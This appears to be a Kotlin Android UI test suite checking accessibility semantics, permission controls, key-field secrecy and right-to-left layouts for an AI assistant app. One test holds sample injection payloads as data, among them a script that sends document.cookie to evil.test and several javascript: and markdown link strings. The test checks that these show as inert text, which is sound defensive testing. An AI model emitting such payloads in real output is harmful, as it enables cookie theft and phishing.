package dev.updraft.android.ui

import android.view.WindowManager
import androidx.compose.ui.semantics.SemanticsActions
import androidx.compose.ui.semantics.SemanticsProperties
import androidx.compose.ui.semantics.getOrNull
import androidx.compose.ui.unit.LayoutDirection
import dev.updraft.android.MemoryTextStore
import dev.updraft.android.Rig
import dev.updraft.android.TestApps
import dev.updraft.android.model.Dest
import dev.updraft.android.model.OnboardStep
import dev.updraft.android.ui.ComposeHarness.Companion.isInteractive
import dev.updraft.android.ui.ComposeHarness.Companion.label
import dev.updraft.android.ui.ComposeHarness.Companion.text
import dev.updraft.core.audit.AuditEntry
import dev.updraft.core.policy.Cap
import dev.updraft.core.provider.ProviderId
import kotlinx.coroutines.ExperimentalCoroutinesApi
import kotlinx.coroutines.test.TestScope
import kotlinx.coroutines.test.UnconfinedTestDispatcher
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

/** TalkBack on every screen: a label and a role on every control, state in words, headings, the panel's structure and the sheets of D5 and D6. */
@OptIn(ExperimentalCoroutinesApi::class)
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34], qualifiers = ComposeHarness.PHONE)
class ScreensSemanticsTest {
    private fun rig(settings: String = """{"schema":1,"onboarded":true}""", scan: Boolean = true): Rig =
        Rig(scope = TestScope(UnconfinedTestDispatcher()), settingsStore = MemoryTextStore(settings)).also { if (scan) it.controller.scan(silent = true) }

    private fun open(r: Rig, dest: Dest? = null): ComposeHarness {
        dest?.let { r.controller.navigate(it) }
        return ComposeHarness { UpdraftApp(r.controller) }
    }

    private fun assertEveryControlIsLabelled(h: ComposeHarness, screen: String) {
        val interactive = h.nodes().filter { it.isInteractive }
        assertTrue("$screen: no controls found", interactive.isNotEmpty())
        for (n in interactive) {
            assertNotNull("$screen: a control has no label: ${n.config}", n.label())
            assertTrue("$screen: ${n.label()} has no role", n.config.contains(SemanticsProperties.Role) || n.config.contains(SemanticsActions.SetText))
        }
        assertTrue("$screen: no heading", h.nodes().any { it.config.contains(SemanticsProperties.Heading) })
    }

    @Test fun welcome() { assertEveryControlIsLabelled(open(rig("{}", false)), "welcome") }

    @Test fun disclosure() { assertEveryControlIsLabelled(open(rig("{}", false)).also { it.click("Continue") }, "disclosure") }

    @Test fun providerWithKeyAndConsent() {
        val r = rig()
        r.controller.selectProvider(ProviderId.OPENAI)
        assertEveryControlIsLabelled(open(r, Dest.Provider), "provider")
    }

    @Test fun providerOnALocalServer() {
        val r = rig()
        r.controller.selectProvider(ProviderId.LAN)
        val h = open(r, Dest.Provider)
        assertEveryControlIsLabelled(h, "provider (lan)")
        assertTrue(h.find("Server address", interactive = false) != null)
    }

    @Test fun homeWithEverythingOnIt() {
        val r = rig("""{"schema":1,"onboarded":true,"notices":["vault-unavailable"]}""")
        r.controller.showBlockedApp(TestApps.music.pkg)
        r.controller.showAnswer("# Title\n- one\n- two")
        val h = open(r)
        assertEveryControlIsLabelled(h, "home")
        assertTrue(h.texts().any { it.contains("Title") })
    }

    @Test fun settings() { assertEveryControlIsLabelled(open(rig(), Dest.Settings), "settings") }

    @Test fun language() { assertEveryControlIsLabelled(open(rig(), Dest.Language), "language") }

    @Test fun activity() {
        val r = rig()
        r.audit.record(AuditEntry(r.now, desc = "Tap button \"OK\""))
        assertEveryControlIsLabelled(open(r, Dest.Activity), "activity")
    }

    @Test fun diagnostics() { assertEveryControlIsLabelled(open(rig(), Dest.Diagnostics), "diagnostics") }

    @Test fun appsPanelWithOneRowOpen() {
        val r = rig()
        val h = open(r, Dest.Apps(TestApps.chat.pkg))
        assertEveryControlIsLabelled(h, "apps")
        assertTrue(h.nodes().count { it.isInteractive } > 25)
    }

    @Test fun theFirstRunPanelHasTheTwoChoices() {
        val r = rig("{}", scan = false)
        r.controller.onboardingNext(); r.controller.onboardingNext(); r.controller.onboardingNext()
        val h = ComposeHarness { UpdraftApp(r.controller) }
        assertNotNull(h.find("Allow recommended"))
        assertNotNull(h.find("I'll choose myself"))
        assertEveryControlIsLabelled(h, "first run")
    }

    // ---------- the panel ----------

    @Test fun everySwitchSpeaksItsStateInWordsAndHasTheSwitchRole() {
        val h = open(rig(), Dest.Apps(TestApps.chat.pkg))
        val switches = h.nodes().filter { it.config.contains(SemanticsProperties.ToggleableState) }
        assertTrue(switches.size > 10)
        for (s in switches) {
            assertEquals(androidx.compose.ui.semantics.Role.Switch, s.config.getOrNull(SemanticsProperties.Role))
            assertTrue(s.label(), s.config.getOrNull(SemanticsProperties.StateDescription) in setOf("On", "Off"))
        }
    }

    @Test fun aRowHasASwitchAndASeparateExpanderForTheSameApp() {
        val h = open(rig(), Dest.Apps())
        val sw = h.nodes().first { it.label()?.startsWith("\u2068Music\u2069") == true && it.config.contains(SemanticsProperties.ToggleableState) }
        val ex = h.nodes().first { it.label() == "\u2068Music\u2069 permissions" && it.config.contains(SemanticsActions.OnClick) }
        assertTrue(sw.id != ex.id)
        assertEquals("Collapsed", ex.config.getOrNull(SemanticsProperties.StateDescription))
        h.click("\u2068Music\u2069 permissions")
        assertEquals("Expanded", h.nodes().first { it.label() == "\u2068Music\u2069 permissions" && it.config.contains(SemanticsActions.OnClick) }.config.getOrNull(SemanticsProperties.StateDescription))
    }

    @Test fun capabilitySwitchesAreDisabledWhileTheAppIsOffAndSayWhy() {
        val h = open(rig(), Dest.Apps(TestApps.chat.pkg))
        val read = h.nodes().first { it.label() == "Read content" }
        assertTrue(read.config.contains(SemanticsProperties.Disabled))
        assertTrue(h.texts().any { it == "Turn \u2068Chat\u2069 on first." })
    }

    @Test fun aHighRiskCapabilitySaysItAsksEveryTime() {
        val h = open(rig(), Dest.Apps(TestApps.chat.pkg))
        val send = h.nodes().first { it.label()?.startsWith("Send messages and replies") == true }
        assertTrue(send.label(), send.label()!!.contains("asks every time"))
        val act = h.nodes().first { it.label() == "Tap, type and scroll" }
        assertFalse(act.label()!!.contains("asks every time"))
    }

    @Test fun clickingTheSwitchTurnsTheAppOnAndTheRowSaysSo() {
        val r = rig()
        val h = open(r, Dest.Apps())
        h.click("\u2068Music\u2069. Off")
        assertTrue(r.controller.permissions.appEnabled(TestApps.music.pkg))
        assertTrue(h.texts().any { it.startsWith("\u2068Music\u2069 turned on") })
        assertTrue(h.nodes().any { it.label()?.startsWith("\u2068Music\u2069. Read content, Tap, type and scroll") == true })
    }

    @Test fun aSensitiveAppAsksForTheScreenLockFromThePanelAndStaysOffWhenRefused() {
        val r = rig()
        val h = open(r, Dest.Apps())
        r.credential.answer = false
        val row = h.nodes().first { it.label()?.startsWith("\u2068Big Bank\u2069. Off") == true }.label()!!
        h.click(row)
        assertEquals(1, r.credential.reasons.size)
        assertFalse(r.controller.permissions.appEnabled(TestApps.bank.pkg))
        assertTrue(h.texts().any { it == "Your screen lock was not confirmed, so nothing changed." })
        r.credential.answer = true
        h.click(row)
        assertEquals(2, r.credential.reasons.size)
        assertTrue(r.controller.permissions.appEnabled(TestApps.bank.pkg))
        assertTrue(h.nodes().any { it.label()?.startsWith("\u2068Big Bank\u2069. Tap, type and scroll") == true })
    }

    @Test fun anAppThatIsNotSensitiveNeverAsksForTheScreenLock() {
        val r = rig()
        val h = open(r, Dest.Apps())
        h.click("\u2068Music\u2069. Off")
        assertEquals(0, r.credential.reasons.size)
    }

    @Test fun protectedAppsHaveNoRowAtAll() {
        val h = open(rig(), Dest.Apps())
        assertTrue(h.nodes().none { it.label()?.contains("Package installer") == true || it.label()?.contains("Updraft.") == true })
    }

    @Test fun theStatusLineIsALiveRegionAndStopShowsOnlyWhileARunIsGoing() {
        val r = rig()
        val h = open(r, Dest.Apps())
        r.controller.scan()
        h.idle()
        val live = h.nodes().first { it.config.contains(SemanticsProperties.LiveRegion) }
        assertTrue(live.text().startsWith("Found 6 apps."))
        assertNull(h.find("Stop"))
        r.controller.markRunning(true)
        h.idle()
        assertNotNull(h.find("Stop"))
        h.click("Stop")
        assertNull(h.find("Stop"))
    }

    @Test fun revokeAllChangesItsLabelAfterTheFirstTap() {
        val r = rig()
        val h = open(r, Dest.Apps())
        h.click("Revoke all")
        assertNotNull(h.find("Tap again to revoke everything"))
        assertNull(h.find("Revoke all"))
    }

    // ---------- disclosure ----------

    @Test fun agreeOpensTheSystemScreenAndNotNowDoesNot() {
        val r = rig("{}", scan = false)
        val h = ComposeHarness { UpdraftApp(r.controller) }
        h.click("Continue")
        h.click("Not now")
        assertEquals(0, r.actions.accessibility)
        val r2 = rig("{}", scan = false)
        val h2 = ComposeHarness { UpdraftApp(r2.controller) }
        h2.click("Continue")
        h2.click("Agree and continue")
        assertEquals(1, r2.actions.accessibility)
        assertEquals(Dest.Onboarding(OnboardStep.PROVIDER), r2.controller.dest)
    }

    @Test fun theDisclosureIsShownBeforeAnythingElseWhenControlIsRequestedFromHome() {
        val r = rig()
        val h = open(r)
        h.click("Turn on control")
        assertNotNull(h.find("Agree and continue"))
        assertEquals(0, r.actions.accessibility)
        h.click("Agree and continue")
        assertEquals(1, r.actions.accessibility)
    }

    // ---------- D5 and D6: the Blocked card ----------

    @Test fun theBlockedCardHasExactlyOneButtonAndItOnlyOpensThePanel() {
        val r = rig()
        r.controller.showBlockedCap(TestApps.chat.pkg, Cap.SEND)
        val h = ComposeHarness { UpdraftTheme("auto", false) { BlockedCard(r.controller, r.controller.blocked!!.message) } }
        val buttons = h.nodes().filter { it.isInteractive }
        assertEquals(listOf("Open Apps & permissions"), buttons.map { it.label() })
        assertTrue(h.texts().any { it.contains("does not have \"Send messages and replies\" permission") })
        val before = r.controller.permissions
        h.click("Open Apps & permissions")
        assertEquals(Dest.Apps(TestApps.chat.pkg), r.controller.dest)
        assertEquals(before, r.controller.permissions)
        assertNull(r.controller.blocked)
    }

    // ---------- model text ----------

    @Test fun hostileAnswerTextIsPlainCharactersWithNoLinkNoStyleAndNoClick() {
        val hostile = listOf(
            "[click](https://evil.test/?k=KEY)", "<script>fetch(\"https://evil.test/\"+document.cookie)</script>", "![x](https://evil.test/p.png)",
            "javascript:alert(1)", "<a href=\"https://evil.test/\">here</a>", "**bold** `code` https://evil.test/", "# Heading\n1. one\n- two",
        )
        val r = rig()
        val h = ComposeHarness { UpdraftTheme("auto", false) { AnswerView(r.controller, hostile.joinToString("\n\n")) } }
        for (n in h.nodes()) {
            val texts = n.config.getOrNull(SemanticsProperties.Text) ?: continue
            for (t in texts) {
                assertTrue("link annotation on ${t.text}", t.getLinkAnnotations(0, t.length).isEmpty())
                assertTrue("styled run in ${t.text}", t.spanStyles.isEmpty() && t.paragraphStyles.isEmpty())
            }
        }
        assertEquals("only the Close button can be pressed", listOf("Close answer"), h.nodes().filter { it.isInteractive }.map { it.label() })
        val all = h.texts().joinToString("\n")
        for (frag in listOf("[click](https://evil.test/?k=KEY)", "<script>fetch", "![x](https://evil.test/p.png)", "javascript:alert(1)", "<a href=\"https://evil.test/\">here</a>")) {
            assertTrue(frag, all.contains(frag))
        }
        assertTrue("markers are not rendered as styling: bold and code are plain", all.contains("bold code https://evil.test/"))
    }

    @Test fun anAnswerIsCutAtTheLimitAndStillOnlyText() {
        val r = rig()
        val h = ComposeHarness { UpdraftTheme("auto", false) { AnswerView(r.controller, "x".repeat(ANSWER_MAX_CHARS * 3)) } }
        assertTrue(h.texts().sumOf { it.length } < ANSWER_MAX_CHARS + 200)
    }

    @Test fun anActivityLineShowsAnotherAppsTextAsPlainText() {
        val r = rig()
        r.audit.record(AuditEntry(r.now, desc = "Tap button \"[click](https://evil.test)\""))
        val h = open(r, Dest.Activity)
        assertTrue(h.texts().any { it.contains("[click](https://evil.test)") })
        assertEquals(null, h.nodes().firstOrNull { n -> n.config.getOrNull(SemanticsProperties.Text)?.any { it.getLinkAnnotations(0, it.length).isNotEmpty() } == true })
    }

    // ---------- keys, windows, language ----------

    @Test fun theKeyFieldIsAPasswordFieldAndTheKeyIsNeverOnTheTree() {
        val r = rig()
        r.controller.selectProvider(ProviderId.OPENAI)
        r.controller.setKey(ProviderId.OPENAI, "sk-test-SENTINEL-0123456789")
        val h = open(r, Dest.Provider)
        val field = h.nodes().first { it.label() == "API key" && it.config.contains(SemanticsActions.SetText) }
        assertTrue(field.config.contains(SemanticsProperties.Password))
        for (n in h.nodes()) {
            assertFalse(n.text().contains("SENTINEL"))
            assertFalse(n.label().orEmpty().contains("SENTINEL"))
            // The field's own EditableText holds what was typed (TalkBack announces a password field as such and never reads it out).
            if (!n.config.contains(SemanticsProperties.Password)) assertFalse((n.config.getOrNull(SemanticsProperties.EditableText)?.text ?: "").contains("SENTINEL"))
        }
    }

    @Test fun theKeyScreenKeepsTheWindowOutOfScreenshotsAndGivesItBack() {
        val r = rig()
        val h = open(r, Dest.Provider)
        assertTrue(h.activity.window.attributes.flags and WindowManager.LayoutParams.FLAG_SECURE != 0)
        r.controller.back()
        h.idle()
        assertEquals(0, h.activity.window.attributes.flags and WindowManager.LayoutParams.FLAG_SECURE)
    }

    @Test fun arabicSwitchesTheDirectionAndTheWords() {
        val r = rig()
        r.controller.setUiLocale("ar")
        var dir: LayoutDirection? = null
        val h = ComposeHarness { UpdraftApp(r.controller) { dir = it } }
        assertEquals(LayoutDirection.Rtl, dir)
        assertTrue(h.texts().none { it == "Settings" })
        assertNotNull(h.find("\u0627\u0644\u0625\u0639\u062F\u0627\u062F\u0627\u062A".takeIf { false } ?: r.controller.t("settings.title")))
        r.controller.setUiLocale("")
        h.idle()
        assertTrue(h.find("Settings") != null)
    }

    @Test fun urduIsRightToLeftAndEnglishIsNot() {
        for ((tag, want) in listOf("ur" to LayoutDirection.Rtl, "en" to LayoutDirection.Ltr, "ja" to LayoutDirection.Ltr, "hi" to LayoutDirection.Ltr)) {
            val r = rig()
            r.controller.setUiLocale(tag)
            var dir: LayoutDirection? = null
            ComposeHarness { UpdraftApp(r.controller) { dir = it } }
            assertEquals(tag, want, dir)
        }
    }

    @Test fun theLanguageListHasFourteenLanguagesAndMarksTheUnreviewedAsBeta() {
        val r = rig()
        val h = open(r, Dest.Language)
        val choices = h.nodes().filter { it.config.contains(SemanticsProperties.Selected) && it.config.getOrNull(SemanticsProperties.Role) == androidx.compose.ui.semantics.Role.RadioButton }
        assertTrue(choices.size >= 15 + 23)
        assertNotNull(h.find("English"))
        assertTrue(h.nodes().any { it.label()?.contains("(beta)") == true })
        val de = h.nodes().first { it.label()?.startsWith("Deutsch") == true }
        h.click(de.label()!!)
        assertEquals("de", r.controller.settings.uiLocale)
    }

    @Test fun aControlWithoutALabelCannotBeBuilt() {
        for (bad in listOf("", "  ", "\n")) {
            try {
                requireLabel(bad, "a button")
                org.junit.Assert.fail("accepted an empty label")
            } catch (e: IllegalArgumentException) {
                assertEquals("a button needs a label", e.message)
            }
        }
        requireLabel("Okay", "a button")
    }
}
